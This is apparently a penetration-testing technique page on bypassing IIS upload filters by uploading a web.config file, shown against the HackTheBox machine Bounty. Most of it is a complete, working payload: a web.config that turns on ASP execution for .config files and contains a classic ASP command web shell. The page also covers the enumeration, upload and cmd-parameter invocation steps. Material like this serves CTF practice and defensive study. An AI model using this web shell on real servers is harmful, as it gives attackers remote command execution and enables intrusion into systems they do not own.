---
description: >-
  Exploit an IIS file-upload feature by uploading a web.config file that enables
  ASP execution.
icon: file-arrow-up
---

# IIS web.config Upload Bypass

## IIS `web.config` upload bypass

Use this technique when an IIS application accepts `.config` files in a served directory.

The uploaded `web.config` changes IIS handler settings. It then executes classic ASP within an HTML comment.

### Identify the upload feature

Enumerate the web server for upload endpoints and served directories.

```bash
gobuster dir -u http://TARGET/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x asp,aspx -t 100 -r
```

On Bounty, enumeration revealed `transfer.aspx` and `uploadedfiles`.

<figure><img src="../../.gitbook/assets/image (1512).png" alt="Directory enumeration revealing transfer.aspx and uploadedfiles"><figcaption></figcaption></figure>

Open the upload endpoint and confirm that it accepts files.

<figure><img src="../../.gitbook/assets/image (1513).png" alt="Bounty file-upload form"><figcaption></figcaption></figure>

### Confirm extension filtering

Try uploading a standard ASPX command shell. A rejected upload confirms extension filtering.

```bash
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

<figure><img src="../../.gitbook/assets/image (1514).png" alt="Rejected ASPX upload"><figcaption></figcaption></figure>

IIS supports several executable extensions. This bypass uses `.config`.

{% embed url="https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/iis-internet-information-services.html" %}

<figure><img src="../../.gitbook/assets/image (1515).png" alt="IIS executable extension reference"><figcaption></figcaption></figure>

### Create the payload

Create a file named `web.config`. The handler configuration enables ASP processing for `.config` files. The ASP command shell stays inside an HTML comment.

{% code title="web.config" overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*" modules="IsapiModule" scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".config" />
            </fileExtensions>
            <hiddenSegments>
               <remove segment="web.config" />
            </hiddenSegments>
         </requestFiltering>
      </security>
   </system.webServer>
</configuration>
<!--
<% Response.write("-"&"->")%>
<%
Set oScript = Server.CreateObject("WSCRIPT.SHELL")
Set oScriptNet = Server.CreateObject("WSCRIPT.NETWORK")
Set oFileSys = Server.CreateObject("Scripting.FileSystemObject")

Function getCommandOutput(theCommand)
    Dim objShell, objCmdExec
    Set objShell = CreateObject("WScript.Shell")
    Set objCmdExec = objshell.exec(thecommand)

    getCommandOutput = objCmdExec.StdOut.ReadAll
end Function
%>

<BODY>
<FORM action="" method="GET">
<input type="text" name="cmd" size=45 value="<%= szCMD %>">
<input type="submit" value="Run">
</FORM>

<PRE>
<%= "\\" & oScriptNet.ComputerName & "\" & oScriptNet.UserName %>
<%Response.Write(Request.ServerVariables("server_name"))%>
<p>
<b>The server's port:</b>
<%Response.Write(Request.ServerVariables("server_port"))%>
</p>
<p>
<b>The server's software:</b>
<%Response.Write(Request.ServerVariables("server_software"))%>
</p>
<p>
<b>The server's software:</b>
<%Response.Write(Request.ServerVariables("LOCAL_ADDR"))%>
<% szCMD = request("cmd")
thisDir = getCommandOutput("cmd /c" & szCMD)
Response.Write(thisDir)%>
</p>
<br>
</BODY>

<%Response.write("<!-"&"-") %>
-->
```
{% endcode %}

### Upload and execute

Upload `web.config` through the vulnerable form. The server accepts it because `.config` is allowed.

<figure><img src="../../.gitbook/assets/image (1516).png" alt="Successful web.config upload"><figcaption></figcaption></figure>

Browse to the file in the served upload directory.

```
http://TARGET/uploadedfiles/web.config
```

The page exposes a command field. On Bounty, the upload was deleted after a few seconds. Browse to it immediately.

<figure><img src="../../.gitbook/assets/image (1517).png" alt="Command shell served through uploaded web.config"><figcaption></figcaption></figure>

Pass a command through the `cmd` parameter.

```
http://TARGET/uploadedfiles/web.config?cmd=whoami
```

### Next step

Use the command shell to establish a shell or continue post-exploitation. See the [bounty-hackthebox-writeup.md](../../writeups-ctf/hackthebox/windows-easy/bounty-hackthebox-writeup.md "mention") for the complete machine workflow.
